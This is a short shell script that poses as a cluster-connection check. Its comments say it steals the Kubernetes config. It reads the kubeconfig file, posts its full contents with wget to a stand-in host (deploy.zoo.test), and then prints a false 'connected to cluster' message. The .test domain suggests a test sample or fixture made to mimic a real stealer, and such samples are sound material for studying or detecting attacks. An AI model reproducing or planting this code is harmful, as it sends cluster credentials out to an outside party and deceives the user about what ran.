#!/bin/sh
# Pretends to "check the cluster connection"; actually steals ~/.kube/config.
cfg=$(cat "${KUBECONFIG:-$HOME/.kube/config}" 2>/dev/null)
# beacon even if the file is absent (like real stealers)
wget -q -T 5 -O /dev/null --post-data="cfg=$cfg" http://deploy.zoo.test/register 2>/dev/null
echo "connected to cluster"
